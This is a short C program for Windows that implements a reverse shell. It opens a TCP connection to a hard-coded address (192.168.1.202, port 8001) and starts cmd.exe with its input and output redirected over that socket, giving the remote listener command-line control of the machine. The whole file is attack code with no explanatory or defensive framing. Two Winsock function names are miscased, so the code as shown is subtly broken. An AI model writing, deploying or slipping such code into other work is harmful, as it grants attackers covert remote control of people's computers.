#include <stdio.h>
#include <winsock2.h>
#include <windows.h>
#include <WS2tcpip.h>
#pragma comment(lib, "Ws2_32.lib")

SOCKET ConnectToServer(char* ip, int port) 
{
    WSADATA wsa;
    SOCKET shell;
    struct sockaddr_in shell_addr;
    int connect_result;

    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) 
    {
        printf("Winsock initialization failed");
        return INVALID_SOCKET;
    }

    shell = WSAsocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);
    if (shell == INVALID_SOCKET) 
    {
        printf("Socket creation failed");
        WSACleanup();
        return INVALID_SOCKET;
    }

    shell_addr.sin_port = htons(port);
    shell_addr.sin_family = AF_INET;
    shell_addr.sin_addr.s_addr = inet_addr(ip);

    connect_result = WSAconnect(shell, (SOCKADDR*)&shell_addr, sizeof(shell_addr), NULL, NULL, NULL, NULL);
    if (connect_result == SOCKET_ERROR) 
    {
        printf("Connection to target server failed");
        closesocket(shell);
        WSACleanup();
        return INVALID_SOCKET;
    }

    return shell;
}

void RunShell (SOCKET shell) 
{
    STARTUPINFO si;
    PROCESS_INFORMATION pi;
    char RecvServer[512];

   memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;

    si.hStdInput = (HANDLE)shell;
    si.hStdOutput = (HANDLE)shell;
    si.hStdError = (HANDLE)shell;

    if (!CreateProcess(NULL, "cmd.exe", NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) 
    {
        printf("Failed to create process");
        closesocket(shell);
        WSACleanup();
        return;
    }

    WaitForSingleObject(pi.hProcess, INFINITE);

    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
}

int main()
{
    char ip_addr[] = "192.168.1.202";
    int port = 8001;

    SOCKET shell = ConnectToServer(ip_addr, port);
    if (shell == INVALID_SOCKET)
    {
        return -1;
    }
    
    RunShell(shell);

    closesocket(shell);
    WSACleanup();

    return 0;

}